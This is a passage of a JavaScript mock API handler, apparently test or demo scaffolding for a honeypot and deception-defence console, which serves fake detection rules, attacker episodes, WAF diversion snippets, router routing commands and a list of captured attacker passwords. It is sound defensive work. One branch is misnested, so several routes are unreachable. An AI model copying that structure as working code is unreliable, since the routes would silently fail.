        body: Buffer.from('PK\x03\x04canary-docx-demo'),
      });
    }
    if (path === '/scenarios') {
      return reply({ items: scenarioBlueprints });
    }
    if (path.startsWith('/scenarios/') && path.endsWith('/deploy') && req.method() === 'POST') {
      const id = decodeURIComponent(path.split('/')[2]);
      const sc = scenarioBlueprints.find((item) => item.id === id) || scenarioBlueprints[0];
      return reply({
        scenario_id: sc.id,
        scenario_group: sc.name,
        pots: sc.components.map((c, idx) => ({
          id: `pot-sc-${idx + 1}`,
          name: `${sc.id}-${c.service_code}`,
          service_code: c.service_code,
          port: c.default_port,
        })),
        ...(sc.supports_canary_wiring ? { canary_id: 'bc-db-dmz-01' } : {}),
      });
    }
    if (path === '/mitre/matrix') {
      return reply(mitreMatrixPayload);
    }
    if (path === '/detection-rules') {
      let filtered = builtinDetectionRules;
      if (params.category) filtered = filtered.filter((r) => r.category === params.category);
      if (params.severity) filtered = filtered.filter((r) => r.severity === params.severity);
      if (params.source) filtered = filtered.filter((r) => r.source === params.source);
      if (params.mitre) {
        const m = params.mitre.trim().toUpperCase();
        filtered = filtered.filter((r) =>
          Array.isArray(r.mitre_techniques) && r.mitre_techniques.some((t) => t.toUpperCase() === m || t.toUpperCase().startsWith(`${m}.`)),
        );
      }
      if (params.search) {
        const q = params.search.trim().toLowerCase();
        filtered = filtered.filter((r) => r.name.toLowerCase().includes(q) || r.rule_key.toLowerCase().includes(q) || r.external_id.toLowerCase().includes(q));
      }
      const p = Math.max(1, Number(params.page || 1));
      const size = Math.max(1, Number(params.page_size || 200));
      const slice = filtered.slice((p - 1) * size, p * size);
      return reply({ items: slice, total: filtered.length, page: p, page_size: size });
    }
    if (path === '/detection/pipeline/status') {
      return reply({
        agent_rules: { revision_text: '1766700000000000001', rule_count: builtinDetectionRules.length },
        server_rules: { revision_text: '1766700000000000001', rule_count: builtinDetectionRules.length },
        nodes: {
          total: nodes.length,
          synced: nodes.length,
          stale: 0,
          pending: 0,
          error: 0,
          queued_events: 420,
          items: nodes.slice(0, 4).map((n) => ({
            id: n.id,
            name: n.name,
            group: n.group,
            node_status: n.status,
            agent_version: n.version,
            revision_text: '1766700000000000001',
            target_revision_text: '1766700000000000001',
            rule_count: builtinDetectionRules.length,
            sync_status: 'synced',
            synced_at: isoAgo(30_000),
            queued_events: n.queued_events || 0,
          })),
        },
      });
    }
    if (path === '/canary/breadcrumbs') {
      return reply({ items: canaryBreadcrumbs, total: canaryBreadcrumbs.length, page: 1, page_size: 20 });
    }
    if (path === '/canary/graph') {
      return reply({
        summary: {
          total_breadcrumbs: canaryBreadcrumbs.length,
          active_breadcrumbs: 1,
          triggered_breadcrumbs: 1,
          pivot_events: 3,
          distinct_attackers: 1,
        },
        nodes: [
          { id: 'node:node-dmz-01', kind: 'source_node', ref_id: 'node-dmz-01', label: 'DMZ-Edge-01', ip: '192.0.2.12', status: 'online' },
          { id: 'decoy:dec-1', kind: 'decoy', ref_id: 'dec-1', label: '/Users/shared/.db-backup.env', hit_count: 3, last_hit_at: isoAgo(18 * 60_000) },
          { id: 'attacker:203.0.113.55', kind: 'attacker', ref_id: '203.0.113.55', label: '203.0.113.55', ip: '203.0.113.55' },
          { id: 'pot:pot-mysql-prod', kind: 'target_pot', ref_id: 'pot-mysql-prod', label: '核心业务 MySQL (10.20.0.22:3306)', ip: '10.20.0.22', service: 'mysql' },
          { id: 'node:node-mac-02', kind: 'source_node', ref_id: 'node-mac-02', label: 'Mac-Bastion-02', ip: '10.20.0.21', status: 'online' },
          { id: 'decoy:dec-2', kind: 'decoy', ref_id: 'dec-2', label: '/root/.kube/config', hit_count: 0 },
          { id: 'pot:pot-web-dmz', kind: 'target_pot', ref_id: 'pot-web-dmz', label: '财务门户 HTTPS (192.0.2.12:18443)', ip: '192.0.2.12', service: 'https' },
        ],
        edges: [
          { id: 'edge-dep-1', kind: 'deployed_on', from: 'node:node-dmz-01', to: 'decoy:dec-1', breadcrumb_id: 'bc-db-dmz-01' },
          { id: 'edge-lure-1', kind: 'lures_to', from: 'decoy:dec-1', to: 'pot:pot-mysql-prod', breadcrumb_id: 'bc-db-dmz-01', token_kind: 'db_password' },
          {
            id: 'edge-pivot-1',
            kind: 'pivoted_to',
            from: 'attacker:203.0.113.55',
            to: 'pot:pot-mysql-prod',
            breadcrumb_id: 'bc-db-dmz-01',
            decoy_id: 'dec-1',
            source_node_id: 'node-dmz-01',
            matched_field: 'password',
            hit_count: 3,
            time_to_pivot_seconds: 50,
            sample_event_id: 'evt-canary-01',
          },
          { id: 'edge-dep-2', kind: 'deployed_on', from: 'node:node-mac-02', to: 'decoy:dec-2', breadcrumb_id: 'bc-kube-prod-02' },
          { id: 'edge-lure-2', kind: 'lures_to', from: 'decoy:dec-2', to: 'pot:pot-web-dmz', breadcrumb_id: 'bc-kube-prod-02', token_kind: 'kube_token' },
        ],
        observed_at: isoAgo(10_000),
      });
    }
    if (path === '/personas') {
      return reply({ items: personas });
    }
    if (path === '/personas/coherence') {
      return reply({
        summary: { evaluated_nodes: 4, coherent_nodes: 3, warning_nodes: 0, contradictory_nodes: 1, average_score: 88 },
        items: [
          {
            node_id: 'node-dmz-01',
            bind_ip: '192.0.2.12',
            node_name: 'DMZ-Edge-01',
            node_os: 'linux',
            network_domain_id: DMZ_DOMAIN_ID,
            detected_persona: 'mixed',
            status: 'contradictory',
            score: 52,
            findings: [{
              code: 'OS_PERSONA_CONTRADICTION',
              severity: 'high',
              message: '同一节点同时运行 iis-windows HTTPS 蜜罐与 Ubuntu OpenSSH Banner',
              pot_ids: ['pot-web-dmz'],
              remediation: '对该节点统一应用 linux-app-node 主机指纹配置',
            }],
          },
        ],
        observed_at: isoAgo(10_000),
      });
    }
    if (path === '/asset-markers') {
      return reply({ items: assetMarkers, total: assetMarkers.length });
    }

    if (path === '/alerts') {
      const filtered = params.status ? alerts.filter((a) => a.status === params.status) : alerts;
      return reply({ items: filtered, total: filtered.length });
    }
    if (path.startsWith('/alerts/') && path.endsWith('/context')) {
      const alertID = decodeURIComponent(path.split('/')[2]);
      return reply({
        alert_id: alertID,
        status: 'new',
        acked_at: null,
        rule: { kind: 'detection', current_name: 'SQL 注入联合查询探测（WAF 牵引确认）' },
        deliveries: [
          { channel_name: 'SOAR 自动研判编排网关', channel_type: 'soar', status: 'sent', attempt: 1, delivered_at: isoAgo(3.8 * 60_000) },
          { channel_name: 'SecOps 应急响应 Webhook', channel_type: 'webhook', status: 'sent', attempt: 1, delivered_at: isoAgo(3.7 * 60_000) },
          { channel_name: '安全运营值班群', channel_type: 'feishu', status: 'sent', attempt: 1, delivered_at: isoAgo(3.6 * 60_000) },
        ],
      });
    }

    if (path === '/events') {
      if (params.event_type === 'port.scan') {
        return reply({ items: scanEvents, total: scanEvents.length, total_known: true, max_page: 100 });
      }
      return reply({ items: events, total: 1842, total_known: true, max_page: 100 });
    }
    if (path === '/events/artifacts') {
      return reply({ items: capturedArtifacts, total: capturedArtifacts.length, page: 1, page_size: 10 });
    }
    if (path.startsWith('/events/') && path.endsWith('/interaction')) {
      return reply({
        items: interactionSteps,
        truncated: false,
        alerts: { total: 2, acknowledged: 1, sent: 2, pending: 0, failed: 0 },
      });
    }
    if (path.startsWith('/events/')) {
      const eventID = decodeURIComponent(path.split('/')[2]);
      return reply(events.find((e) => e.event_id === eventID) || events[0]);
    }

    if (path === '/intel/sources') {
      const to = params.to || new Date(NOW).toISOString();
      const span = (params.window === '7d' ? 7 : 1) * 86_400_000;
      const from = new Date(Date.parse(to) - span).toISOString();
      const items = params.src_ip ? intelSources.filter((s) => s.src_ip === params.src_ip) : intelSources;
      return reply({ from, to, items });
    }
    if (path === '/intel/export/edl') {
      return route.fulfill({ status: 200, contentType: 'text/plain; charset=utf-8', body: '203.0.113.55\n198.51.100.88\n' });
    }
    if (path === '/intel/export/stix') {
      return route.fulfill({ status: 200, contentType: 'application/stix+json; charset=utf-8', body: JSON.stringify({ type: 'bundle', id: 'bundle--00000000-0000-4000-8000-000000000320', objects: [] }) });
    }

    if (path === '/steering/summary') {
      return reply({
        network_domains: 4,
        traction: { enabled_connectors: 4, kill_switch_connectors: 0, enabled_policies: 3, active_leases: 5 },
        dark_ip: { enabled_devices: 2, candidate_leases: 0, active_leases: 4, conflict_yielded_leases: 0 },
        bgp: { total_peers: 2, established_peers: 2, error_peers: 0, announced_prefixes: 4 },
        deliveries: { pending: 0, failed: 0 },
        observed_at: new Date(NOW).toISOString(),
      });
    }
    if (path === '/steering/traction/connectors') {
      return reply({ items: connectors, total: connectors.length });
    }
    if (path.includes('/steering/traction/connectors/') && path.endsWith('/snippets')) {
      return reply({
        feed_url: 'https://console.example.invalid/api/v1/integrations/waf/conn-openresty/feed?format=openresty_lua',
        trigger_url: 'https://console.example.invalid/api/v1/integrations/waf/conn-openresty/trigger',
        openresty_lua: [
          '-- OpenResty access_by_lua_block: Pull Feed + HMAC-SHA256 牵引路由',
          'local hmac = require("resty.hmac")',
          'local ts = tostring(ngx.time())',
          'local client_ip = ngx.var.remote_addr',
          'local uri = ngx.var.host .. ngx.var.request_uri',
          'if honeynet_divert_dict:get(client_ip) then',
          '  local payload = ts .. ":" .. client_ip .. ":" .. uri',
          '  local sig = hmac:new(agent_hmac_secret, hmac.ALGOS.SHA256):final(payload)',
          '  ngx.req.set_header("X-Honeynet-Traction-TS", ts)',
          '  ngx.req.set_header("X-Honeynet-Traction-WAF", "DMZ-OpenResty")',
          '  ngx.req.set_header("X-Honeynet-Traction-Sig", ngx.encode_base64(sig))',
          '  ngx.var.target_upstream = "honeynet_dmz_pot"',
          'end',
        ].join('\n'),
        nginx_map: 'geo $honeynet_divert {\n  default 0;\n  203.0.113.55 1;\n  203.0.113.104 1;\n}',
        safeline: '# SafeLine upstream diversion rule\nupstream honeynet_pot { server 192.0.2.12:18443; }',
        envoy: 'route: { cluster: honeynet_dmz_pot }',
      });
    }
    if (path === '/steering/traction/policies') {
      return reply({ items: policies, total: policies.length });
    }
    if (path === '/steering/traction/leases') {
      return reply({ items: wafLeases, total: wafLeases.length });
    }
    if (path === '/steering/dark-ip/devices') {
      return reply({ items: darkDevices, total: darkDevices.length });
    }
    if (path === '/steering/dark-ip/leases') {
      return reply({ items: darkLeases, total: darkLeases.length });
    }
    if (path === '/steering/bgp/peers') {
      return reply({ items: bgpPeers, total: bgpPeers.length });
    }
    if (path === '/steering/dark-ip/candidates:preview') {
      return reply({
        network_domain_id: PROD_DOMAIN_ID,
        cidr: '10.20.4.0/28',
        candidates: ['10.20.4.3', '10.20.4.4', '10.20.4.6', '10.20.4.7', '10.20.4.8'],
        excluded: [
          { ip: '10.20.4.1', reason: 'protected_address' },
          { ip: '10.20.4.2', reason: 'protected_address' },
          { ip: '10.20.4.5', reason: 'coverage_business_ip' },
          { ip: '10.20.4.9', reason: 'passively_observed_host' },
          { ip: '10.20.4.12', reason: 'node_interface_ip' },
          { ip: '10.20.4.14', reason: 'known_active_asset' },
        ],
      });
    }
    if (path.includes('/steering/dark-ip/leases/') && path.endsWith('/commands')) {
      return reply({
        lease_id: 'lease-dark-01',
        vendor: 'huawei_vrp',
        apply_commands: [
          '# 1. 受保护关键资产旁路规则（优先匹配）',
          'acl number 3900',
          ' rule 5 permit ip destination 10.20.0.1 0',
          ' rule 6 permit ip destination 10.20.4.1 0',
          '# 2. 空闲 IP 牵引策略路由与静态黑洞下一跳',
          'ip route-static vpn-instance vrf-prod 10.20.4.200 32 10.20.4.12 tag 58900 description HONEYNET-DARKIP',
        ].join('\n'),
        rollback_commands: [
          'undo ip route-static vpn-instance vrf-prod 10.20.4.200 32 10.20.4.12',
          'undo acl number 3900',
        ].join('\n'),
        apply_digest: '7f8a9c12b4e50123456789abcdef0123456789abcdef0123456789abcdef1122',
        rollback_digest: '3c4d5e6f7a8b90123456789abcdef0123456789abcdef0123456789abcdef3344',
        protected_bypass_count: 4,
      });
    }
    if (path === '/steering/deliveries') {
      if (path === '/alert-channels') {
      return reply([
        { id: 'ch-wecom-01', name: 'SOC 企业微信群', type: 'wecom', enabled: true },
        { id: 'ch-smtp-01', name: '安全值班邮件 (SMTP)', type: 'email', enabled: true },
        { id: 'ch-soar-01', name: 'SOAR 自动编排网关', type: 'soar', enabled: true },
      ]);
    }
    if (path === '/credential-resources') {
      const creds = [
        { event_id: 'evt-cred-01', ts: isoAgo(3 * 60_000), src_ip: '203.0.113.55', geo: '美国', username: 'admin', password: 'Admin@2026!', auth_response: '', mechanism: 'form', service_code: 'ruoyi', service_name: '若依管理系统' },
        { event_id: 'evt-cred-02', ts: isoAgo(11 * 60_000), src_ip: '198.51.100.88', geo: '新加坡', username: 'root', password: 'Root#12345', auth_response: '', mechanism: 'password', service_code: 'ssh', service_name: 'SSH 服务' },
        { event_id: 'evt-cred-03', ts: isoAgo(24 * 60_000), src_ip: '192.0.2.77', geo: '德国', username: 'corp\\backup_svc', password: '', auth_response: 'NTLMv2:a4f9c2...81e0', mechanism: 'ntlmv2', service_code: 'smb', service_name: 'SMB 文件共享' },
        { event_id: 'evt-cred-04', ts: isoAgo(38 * 60_000), src_ip: '203.0.113.104', geo: '日本', username: 'db_readonly', password: 'db_demo_2026', auth_response: 'mysql_native:7c12...9b44', mechanism: 'mysql_native_password', service_code: 'mysql', service_name: 'MySQL 数据库' },
        { event_id: 'evt-cred-05', ts: isoAgo(52 * 60_000), src_ip: '198.51.100.42', geo: '中国香港', username: 'sslvpn_ops', password: 'Vpn@2026!', auth_response: '', mechanism: 'form', service_code: 'fortigate-sslvpn', service_name: 'FortiGate SSL-VPN' },
        { event_id: 'evt-cred-06', ts: isoAgo(71 * 60_000), src_ip: '10.20.4.91', geo: '内网地址', username: 'default', password: 'redis_pass_01', auth_response: '', mechanism: 'auth', service_code: 'redis', service_name: 'Redis 缓存' },
        { event_id: 'evt-cred-07', ts: isoAgo(96 * 60_000), src_ip: '203.0.113.55', geo: '美国', username: 'ftpuser', password: 'Qwert@9988', auth_response: '', mechanism: 'password', service_code: 'ftp', service_name: 'FTP 服务' },
        { event_id: 'evt-cred-08', ts: isoAgo(134 * 60_000), src_ip: '198.51.100.88', geo: '新加坡', username: 'administrator', password: 'P@ssw0rd!', auth_response: '', mechanism: 'mstshash', service_code: 'rdp', service_name: 'RDP 远程桌面' },
      ];
      let filtered = creds;
      if (params.service) filtered = filtered.filter((c) => c.service_code === params.service);
      if (params.q) {
        const q = params.q.toLowerCase();
        filtered = filtered.filter((c) => JSON.stringify(c).toLowerCase().includes(q));
      }
      return reply({
        items: filtered,
        total: params.service || params.q ? filtered.length : 128,
        page: Number(params.page || 1),
        page_size: Number(params.page_size || 20),
        sensitive_visible: true,
        top_usernames: [
          { value: 'root', count: 42 },
          { value: 'admin', count: 31 },
          { value: 'administrator', count: 19 },
          { value: 'db_readonly', count: 14 },
          { value: 'sslvpn_ops', count: 9 },
        ],
        top_passwords: [
          { value: 'Admin@2026!', count: 27 },
          { value: 'Root#12345', count: 21 },
          { value: 'P@ssw0rd!', count: 18 },
          { value: 'Qwert@9988', count: 11 },
          { value: 'redis_pass_01', count: 8 },
        ],
      });
    }
    const reportSnapshot = {
      title: '2026年第52周安全运营周报',
      period: {
        period_type: 'weekly',
        start: isoAgo(7 * 86_400_000),
        end: new Date(NOW).toISOString(),
        display_start: dayKey(6),
        display_end: dayKey(0),
        timezone: 'Asia/Shanghai',
        label: '本周',
      },
      previous_period: {
        period_type: 'weekly',
        start: isoAgo(14 * 86_400_000),
        end: isoAgo(7 * 86_400_000),
        display_start: dayKey(13),
        display_end: dayKey(7),
        timezone: 'Asia/Shanghai',
        label: '上周',
      },
      deltas: {
        label: '较上周',
        total_events: { current: 7713, previous: 6240, delta: 1473, pct: 23.6 },
        total_alerts: { current: 184, previous: 211, delta: -27, pct: -12.8 },
        pending_alerts: { current: 4, previous: 7, delta: -3, pct: -42.9 },
        episode_count: { current: 28, previous: 23, delta: 5, pct: 21.7 },
        high_risk_episodes: { current: 6, previous: 4, delta: 2, pct: 50.0 },
        dossier_count: { current: 9, previous: 7, delta: 2, pct: 28.6 },
        credential_count: { current: 128, previous: 94, delta: 34, pct: 36.2 },
      },
      posture_snapshot_at: new Date(NOW).toISOString(),
      generated_at: new Date(NOW).toISOString(),
      partial_data: false,
      data_warnings: [],
      kpis: {
        total_events: 7713,
        total_alerts: 184,
        pending_alerts: 4,
        critical_alerts: 12,
        high_alerts: 46,
        episode_count: 28,
        active_episodes: 5,
        high_risk_episodes: 6,
        dossier_count: 9,
        confirmed_dossiers: 3,
        credential_count: 128,
        canary_hits: 4,
        canary_period_triggered: 2,
        total_nodes: nodes.length,
        online_nodes: nodes.length,
        total_pots: pots.length,
        running_pots: pots.length,
        mitre_covered_techniques: 61,
        mitre_total_techniques: 93,
      },
      event_trends: [
        { day: dayKey(6), count: 612 },
        { day: dayKey(5), count: 845 },
        { day: dayKey(4), count: 734 },
        { day: dayKey(3), count: 1190 },
        { day: dayKey(2), count: 956 },
        { day: dayKey(1), count: 1528 },
        { day: dayKey(0), count: 1848 },
      ],
      alert_severity: [
        { label: 'critical', count: 12 },
        { label: 'high', count: 46 },
        { label: 'medium', count: 82 },
        { label: 'low', count: 44 },
      ],
      episode_stages: [
        { label: 'recon', count: 9 },
        { label: 'probing', count: 6 },
        { label: 'credential_access', count: 7 },
        { label: 'lateral_pivot', count: 4 },
        { label: 'payload_staging', count: 2 },
      ],
      service_distribution: [
        { label: 'https', count: 2940 },
        { label: 'ssh', count: 1820 },
        { label: 'mysql', count: 1090 },
        { label: 'smb', count: 865 },
        { label: 'redis', count: 540 },
        { label: 'fortigate-sslvpn', count: 458 },
      ],
      top_alerts: [
        { id: 'alt-rep-01', created_at: isoAgo(3 * 60_000), level: 'critical', status: 'new', title: 'WAF 牵引捕获高危 SQL 注入联合查询探测', source_ip: '203.0.113.55', service: 'https' },
        { id: 'alt-rep-02', created_at: isoAgo(18 * 60_000), level: 'critical', status: 'new', title: '追踪令牌 bc-db-dmz-01 触发内网横向访问', source_ip: '10.20.4.91', service: 'smb' },
        { id: 'alt-rep-03', created_at: isoAgo(45 * 60_000), level: 'high', status: 'acknowledged', title: 'SSH 高频凭据喷洒命中多组弱口令', source_ip: '198.51.100.88', service: 'ssh' },
      ],
      top_episodes: [
        { id: 'ep-01', source_ip: '203.0.113.55', stage: 'payload_staging', risk_score: 94, actor_class: 'interactive_human' },
        { id: 'ep-02', source_ip: '10.20.4.91', stage: 'lateral_pivot', risk_score: 86, actor_class: 'autonomous_crawler' },
        { id: 'ep-03', source_ip: '198.51.100.88', stage: 'credential_access', risk_score: 79, actor_class: 'headless_browser' },
      ],
      top_attackers: [
        { source_ip: '203.0.113.55', geo: '美国', event_count: 1482 },
        { source_ip: '198.51.100.88', geo: '新加坡', event_count: 964 },
        { source_ip: '203.0.113.104', geo: '日本', event_count: 712 },
      ],
      credentials: [
        { event_id: 'evt-cred-01', username: 'admin', password: '••••••••', service: 'ruoyi', source_ip: '203.0.113.55' },
        { event_id: 'evt-cred-02', username: 'root', password: '••••••••', service: 'ssh', source_ip: '198.51.100.88' },
      ],
      canary_summary: [
        { name: '财务备份数据库凭据', token_kind: 'db_profile', source_node_name: 'DMZ-Edge-01', hit_count: 2 },
        { name: '云控制台只读密钥', token_kind: 'aws_credentials', source_node_name: 'Prod-App-01', hit_count: 2 },
      ],
      recommendations: [
        '优先处置 203.0.113.55 的 payload_staging 攻击事件，并复核关联的追踪令牌泄露节点。',
        '针对 SSH 与 FortiGate SSL-VPN 高频弱口令爆破源启用有限 TTL 的封禁或限速租约。',
      ],
    };
    const reportLibrary = [
      {
        id: 'rep-w15-01',
        title: '2026年第52周安全运营周报',
        period_type: 'weekly',
        period_start: reportSnapshot.period.start,
        period_end: reportSnapshot.period.end,
        timezone: 'Asia/Shanghai',
        status: 'ready',
        partial_data: false,
        data_warnings: [],
        summary: {
          period_type: 'weekly',
          total_events: 7713,
          total_alerts: 184,
          pending_alerts: 4,
          episode_count: 28,
          high_risk_episodes: 6,
          dossier_count: 9,
          credential_count: 128,
          canary_hits: 4,
          online_nodes: nodes.length,
          total_nodes: nodes.length,
          partial_data: false,
          warning_count: 0,
        },
        created_by: 'admin',
        created_by_name: '系统管理员',
        generated_at: new Date(NOW).toISOString(),
        created_at: new Date(NOW).toISOString(),
        snapshot: reportSnapshot,
      },
      {
        id: 'rep-w15-02',
        title: '2026年12月安全态势月报（生产核心 VLAN 120）',
        period_type: 'monthly',
        network_domain_id: PROD_DOMAIN_ID,
        network_domain_name: '生产核心 VLAN 120',
        period_start: isoAgo(28 * 86_400_000),
        period_end: new Date(NOW).toISOString(),
        timezone: 'Asia/Shanghai',
        status: 'ready',
        partial_data: false,
        data_warnings: [],
        summary: {
          period_type: 'monthly',
          total_events: 28410,
          total_alerts: 612,
          pending_alerts: 4,
          episode_count: 89,
          high_risk_episodes: 17,
          dossier_count: 24,
          credential_count: 416,
          canary_hits: 7,
          online_nodes: nodes.length,
          total_nodes: nodes.length,
          partial_data: false,
          warning_count: 0,
        },
        created_by: 'scheduler',
        created_by_name: '定时任务',
        generated_at: isoAgo(24 * 3600_000),
        created_at: isoAgo(24 * 3600_000),
        snapshot: reportSnapshot,
      },
    ];
    if (path === '/reports/overview') return reply(reportSnapshot);
    if (path === '/reports' && req.method() === 'GET') {
      return reply({ items: reportLibrary, total: reportLibrary.length, page: 1, page_size: 15 });
    }
    if (path.startsWith('/reports/') && path.endsWith('/export')) {
      return route.fulfill({
        status: 200,
        headers: { 'Content-Type': 'text/html; charset=utf-8', 'X-Content-Type-Options': 'nosniff' },
        body: '<!doctype html><html><body><h1>2026年第52周安全运营周报</h1><p>脱敏报告预览</p></body></html>',
      });
    }
    if (path.startsWith('/reports/') && req.method() === 'GET') {
      const id = decodeURIComponent(path.slice('/reports/'.length));
      return reply(reportLibrary.find((r) => r.id === id) || reportLibrary[0]);
    }
    if (path === '/report-schedules') {
      return reply({
        items: [
          {
            id: 'sch-01',
            name: '每周一安全运营周报',
            period_type: 'weekly',
            timezone: 'Asia/Shanghai',
            run_hour: 9,
            run_minute: 0,
            day_of_week: 1,
            network_domain_id: PROD_DOMAIN_ID,
            channel_ids: ['ch-wecom-01', 'ch-smtp-01'],
            enabled: true,
            next_run_at: isoAhead(24 * 3600_000),
            last_run_at: isoAgo(6 * 86_400_000),
            last_report_id: 'rep-w15-01',
            last_status: 'ready',
            last_error: '',
            revision: 2,
          },
        ],
        total: 1,
        page: 1,
        page_size: 20,
      });
    }

    return reply({ items: [], total: 0 });
    }

    const demoEpisodes = [
      {
        id: 'ep-01',
        network_domain_id: PROD_DOMAIN_ID,
        network_domain_name: '生产核心 VLAN 120',
        dossier_id: 'dos-01',
        source_ip: '203.0.113.55',
        stage: 'payload_staging',
        status: 'active',
        risk_score: 94,
        actor_class: 'interactive_human',
        raw_event_count: 312,
        alert_count: 3,
        distinct_services: 4,
        distinct_targets: 3,
        ingress_modes: ['waf_traction', 'direct'],
        client_fps: ['ja3:e7d705a3286e19ea42f587b344ee6865'],
        canary_ids: ['bc-db-dmz-01'],
        artifact_sha256s: ['e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'],
        mitre_techniques: ['T1190', 'T1078', 'T1059'],
        sequence_hits: ['seq:webshell_to_rce', 'seq:webshell_to_c2'],
        first_seen_at: isoAgo(18 * 3600_000),
        last_seen_at: isoAgo(3 * 60_000),
      },
      {
        id: 'ep-02',
        network_domain_id: PROD_DOMAIN_ID,
        network_domain_name: '生产核心 VLAN 120',
        dossier_id: 'dos-02',
        source_ip: '10.20.4.91',
        stage: 'lateral_pivot',
        status: 'active',
        risk_score: 86,
        actor_class: 'autonomous_crawler',
        raw_event_count: 129,
        alert_count: 1,
        distinct_services: 2,
        distinct_targets: 2,
        ingress_modes: ['darkip_migration'],
        client_fps: ['stack_hint:windows'],
        mitre_techniques: ['T1021.002'],
        first_seen_at: isoAgo(8 * 3600_000),
        last_seen_at: isoAgo(7 * 60_000),
      },
      {
        id: 'ep-03',
        network_domain_id: DMZ_DOMAIN_ID,
        network_domain_name: '互联网边界 DMZ',
        dossier_id: 'dos-03',
        source_ip: '198.51.100.88',
        stage: 'credential_access',
        status: 'active',
        risk_score: 79,
        actor_class: 'headless_browser',
        raw_event_count: 214,
        alert_count: 2,
        distinct_services: 3,
        distinct_targets: 2,
        ingress_modes: ['waf_traction'],
        client_fps: ['ja3:b32309a26951912be7dba376398abc3b'],
        mitre_techniques: ['T1110', 'T1078'],
        sequence_hits: ['seq:intrusion_to_exfil'],
        first_seen_at: isoAgo(15 * 3600_000),
        last_seen_at: isoAgo(9 * 60_000),
      },
      {
        id: 'ep-04',
        network_domain_id: DMZ_DOMAIN_ID,
        network_domain_name: '互联网边界 DMZ',
        dossier_id: 'dos-04',
        source_ip: '198.51.100.42',
        stage: 'probing',
        status: 'active',
        risk_score: 68,
        actor_class: 'spoofed_tool',
        raw_event_count: 94,
        alert_count: 1,
        distinct_services: 3,
        distinct_targets: 2,
        ingress_modes: ['darkip_migration'],
        client_fps: ['hassh:ec7378c1a92f5a8dde7e8b7a1ddf33d1'],
        mitre_techniques: ['T1595'],
        first_seen_at: isoAgo(21 * 3600_000),
        last_seen_at: isoAgo(13 * 60_000),
      },
      {
        id: 'ep-05',
        network_domain_id: VPC_DOMAIN_ID,
        network_domain_name: '云上 VPC-East',
        dossier_id: 'dos-01',
        source_ip: '203.0.113.104',
        stage: 'recon',
        status: 'active',
        risk_score: 48,
        actor_class: 'mass_scanner',
        raw_event_count: 168,
        alert_count: 1,
        distinct_services: 4,
        distinct_targets: 3,
        ingress_modes: ['waf_traction'],
        client_fps: ['stack_hint:stateless_scanner'],
        mitre_techniques: ['T1046'],
        first_seen_at: isoAgo(12 * 3600_000),
        last_seen_at: isoAgo(6 * 60_000),
      },
    ];
    const demoDossiers = [
      {
        id: 'dos-01',
        status: 'confirmed',
        max_stage: 'payload_staging',
        max_risk_score: 94,
        actor_class: 'interactive_human',
        episode_count: 2,
        total_events: 480,
        observed_ips: ['203.0.113.55', '203.0.113.104'],
        identity_anchors: ['canary_breadcrumb:bc-db-dmz-01', 'rare_artifact:e3b0c44298fc1c149afbf4c8996fb924'],
        client_fps: ['ja3:e7d705a3286e19ea42f587b344ee6865', 'stack_hint:linux'],
        patient_zero_nodes: ['node-dmz-01'],
        mitre_techniques: ['T1190', 'T1078', 'T1059.004', 'T1105'],
        sequence_hits: ['seq:webshell_to_rce', 'seq:webshell_to_c2'],
        confirmed_reason: 'canary_pivot',
        first_seen_at: isoAgo(18 * 3600_000),
        last_seen_at: isoAgo(3 * 60_000),
      },
      {
        id: 'dos-03',
        status: 'confirmed',
        max_stage: 'credential_access',
        max_risk_score: 84,
        actor_class: 'headless_browser',
        episode_count: 1,
        total_events: 214,
        observed_ips: ['198.51.100.88', '192.0.2.77'],
        identity_anchors: ['tract_sid:tr-waf-9921a', 'rare_artifact:7d865e959b2466918c9863afca942d0f'],
        client_fps: ['ja3:b32309a26951912be7dba376398abc3b'],
        mitre_techniques: ['T1110', 'T1041'],
        sequence_hits: ['seq:intrusion_to_exfil'],
        confirmed_reason: 'rare_artifact_cross_ip',
        first_seen_at: isoAgo(15 * 3600_000),
        last_seen_at: isoAgo(9 * 60_000),
      },
      {
        id: 'dos-04',
        status: 'confirmed',
        max_stage: 'probing',
        max_risk_score: 76,
        actor_class: 'spoofed_tool',
        episode_count: 1,
        total_events: 94,
        observed_ips: ['198.51.100.42'],
        identity_anchors: ['ssh_key_fp:SHA256:k9xM4vL2pQ8zR1tW3yB7nC5d'],
        client_fps: ['hassh:ec7378c1a92f5a8dde7e8b7a1ddf33d1'],
        mitre_techniques: ['T1595.002', 'T1021.004'],
        confirmed_reason: 'ssh_key_cross_ip',
        first_seen_at: isoAgo(21 * 3600_000),
        last_seen_at: isoAgo(13 * 60_000),
      },
      {
        id: 'dos-02',
        status: 'tracking',
        max_stage: 'lateral_pivot',
        max_risk_score: 86,
        actor_class: 'autonomous_crawler',
        episode_count: 1,
        total_events: 129,
        observed_ips: ['10.20.4.91'],
        identity_anchors: [],
        client_fps: ['stack_hint:windows'],
        first_seen_at: isoAgo(8 * 3600_000),
        last_seen_at: isoAgo(7 * 60_000),
      },
    ];

    if (path === '/episodes') {
      const filtered = demoEpisodes.filter((e) => {
        if (params.stage && e.stage !== params.stage) return false;
        if (params.status && e.status !== params.status) return false;
        if (params.actor_class && e.actor_class !== params.actor_class) return false;
        if (params.source_ip && e.source_ip !== params.source_ip) return false;
        if (params.network_domain_id && e.network_domain_id !== params.network_domain_id) return false;
        if (params.min_risk && e.risk_score < Number(params.min_risk)) return false;
        if (params.max_risk && e.risk_score > Number(params.max_risk)) return false;
        return true;
      });
      const stageCounts = { recon: 0, probing: 0, credential_access: 0, lateral_pivot: 0, payload_staging: 0 };
      for (const ep of demoEpisodes) {
        if (ep.stage in stageCounts) stageCounts[ep.stage] += 1;
      }
      const distinctSources = new Set(filtered.map((e) => e.source_ip)).size;
      const totalTargets = filtered.reduce((acc, e) => acc + (e.distinct_targets || 0), 0);
      return reply({
        items: filtered,
        total: filtered.length,
        page: Number(params.page || 1),
        page_size: Number(params.page_size || 15),
        stage_counts: stageCounts,
        stage_total: demoEpisodes.length,
        summary: {
          total: filtered.length,
          high_risk: filtered.filter((e) => e.risk_score >= 70).length,
          distinct_sources: distinctSources,
          total_targets: totalTargets,
          active_count: filtered.filter((e) => e.status === 'active').length,
        },
      });
    }
    if (path.startsWith('/episodes/') && path.endsWith('/promote-incident') && req.method() === 'POST') {
      const id = decodeURIComponent(path.split('/')[2]);
      const ep = demoEpisodes.find((e) => e.id === id) || demoEpisodes[0];
      return reply({
        episode: { ...ep, status: 'promoted_incident', promoted_incident_id: 'inc-demo-01' },
